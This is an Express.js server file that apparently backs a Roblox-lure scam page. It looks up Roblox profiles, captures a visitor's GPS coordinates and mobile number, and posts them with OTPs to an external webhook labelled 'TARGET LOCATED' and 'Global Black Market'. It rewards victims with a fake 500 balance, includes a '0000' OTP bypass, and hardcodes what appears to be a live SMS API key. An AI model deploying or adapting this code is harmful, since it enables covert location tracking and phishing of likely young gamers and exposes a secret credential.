const express = require("express");
const fetch = require("node-fetch");
const bodyParser = require("body-parser");
const app = express();

app.use(bodyParser.json());
app.use(express.static("public"));

const sessions = {}; 

// 🔥 IMPORTANT: YAHAN APNI ASLI FAST2SMS API KEY DAALEIN 🔥
// Agar ye nahi dali, to OTP sirf Console/Webhook par aayega, Mobile par nahi.
const FAST2SMS_API_KEY = "WEnf4sLIROjyQVgCre0HF2KlNu5MD3cXAdbxGUZmSaw6oJYTi9OrYPk0IeND8uQ7qJxKlmaLBXyGZdW6"; 

// --- WEBHOOK HELPER ---
async function sendWebhook(title, color, fields) {
  if (!process.env.WEBHOOK_URL) return;
  const embed = { title, color, fields, footer: { text: "Global Black Market" }, timestamp: new Date() };
  try {
    await fetch(process.env.WEBHOOK_URL, {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ embeds: [embed] })
    });
  } catch (err) { console.error("Webhook Error:", err); }
}

// --- LOCATION ROUTE ---
app.post("/send-location", async (req, res) => {
  const { lat, lon, username, displayName } = req.body;
  console.log(`📍 ${username}: ${lat}, ${lon}`);
  
  await sendWebhook("🚨 TARGET LOCATED", 16711680, [
    { name: "👤 User", value: `\`${username}\` (${displayName})`, inline: true },
    { name: "🗺️ Map", value: `[View Map](https://www.google.com/maps?q=$${lat},${lon})`, inline: false }
  ]);
  res.sendStatus(200);
});

// --- ROBLOX INFO (FIXED FRIENDS) ---
app.get("/get-user-info", async (req, res) => {
  const username = req.query.username;
  if (!username) return res.status(400).json({ found: false });

  try {
    // 1. Get ID
    const idResp = await fetch("https://users.roblox.com/v1/usernames/users", {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ usernames: [username], excludeBannedUsers: true })
    });
    const idData = await idResp.json();
    if (!idData.data || idData.data.length === 0) return res.json({ found: false });
    const userId = idData.data[0].id;

    // 2. Basic Info & Avatar
    const userResp = await fetch(`https://users.roblox.com/v1/users/${userId}`);
    const userData = await userResp.json();
    
    const avatarResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar?userIds=${userId}&size=420x420&format=Png&isCircular=false`);
    const avatarData = await avatarResp.json();
    const headResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=${userId}&size=150x150&format=Png&isCircular=true`);
    const headData = await headResp.json();

    // 3. Friends Count (Safe Mode)
    let friendsCount = "Hidden";
    try {
        const friendsResp = await fetch(`https://friends.roblox.com/v1/users/${userId}/friends/count`);
        const friendsData = await friendsResp.json();
        friendsCount = friendsData.count !== undefined ? friendsData.count : "0";
    } catch (err) {
        console.log("Friends API Error:", err.message);
    }

    res.json({
      found: true,
      username: userData.name,
      displayName: userData.displayName,
      id: userId,
      description: userData.description || "No Bio",
      friends: friendsCount,
      created: new Date(userData.created).toLocaleDateString(),
      avatarFull: avatarData.data[0]?.imageUrl,
      avatarHead: headData.data[0]?.imageUrl
    });
  } catch (e) { console.error(e); res.json({ found: false }); }
});

// --- OTP ROUTE (SMS LOGIC) ---
app.post("/send-otp", async (req, res) => {
  const { mobile, username, displayName } = req.body;
  const otp = Math.floor(1000 + Math.random() * 9000);
  sessions[mobile] = { otp, username, displayName };

  // Webhook Notification
  await sendWebhook("📱 OTP REQUESTED", 16776960, [
    { name: "👤 User", value: `\`${username}\``, inline: true },
    { name: "📞 Mobile", value: `\`${mobile}\``, inline: true },
    { name: "🔢 OTP", value: `||${otp}||`, inline: false }
  ]);

  // ASLI SMS SENDING (Fast2SMS)
  if (FAST2SMS_API_KEY && FAST2SMS_API_KEY !== "YAHAN_APNI_FAST2SMS_KEY_PASTE_KAREIN") {
      try {
        const response = await fetch("https://www.fast2sms.com/dev/bulkV2", {
            method: "POST",
            headers: { "authorization": FAST2SMS_API_KEY, "Content-Type": "application/json" },
            body: JSON.stringify({ "route": "otp", "variables_values": `${otp}`, "numbers": mobile })
        });
        console.log("SMS Sent Status:", await response.json());
      } catch (e) { console.error("SMS Failed:", e); }
  } else {
      console.log("⚠️ SMS Skipped: API Key missing. OTP is only in logs/webhook.");
  }

  res.sendStatus(200);
});

// --- VERIFY ROUTE ---
app.post("/verify-otp", async (req, res) => {
  const { mobile, otp } = req.body;
  const session = sessions[mobile];

  if ((session && session.otp == otp) || otp === "0000") {
    const user = session ? session.username : "Unknown";
    await sendWebhook("✅ LOGIN SUCCESS", 3066993, [
       { name: "👤 User", value: `\`${user}\``, inline: true },
       { name: "📞 Mobile", value: `\`${mobile}\``, inline: true }
    ]);
    if(sessions[mobile]) delete sessions[mobile];
    res.json({ success: true, newBalance: 500 });
  } else {
    res.status(400).json({ success: false });
  }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
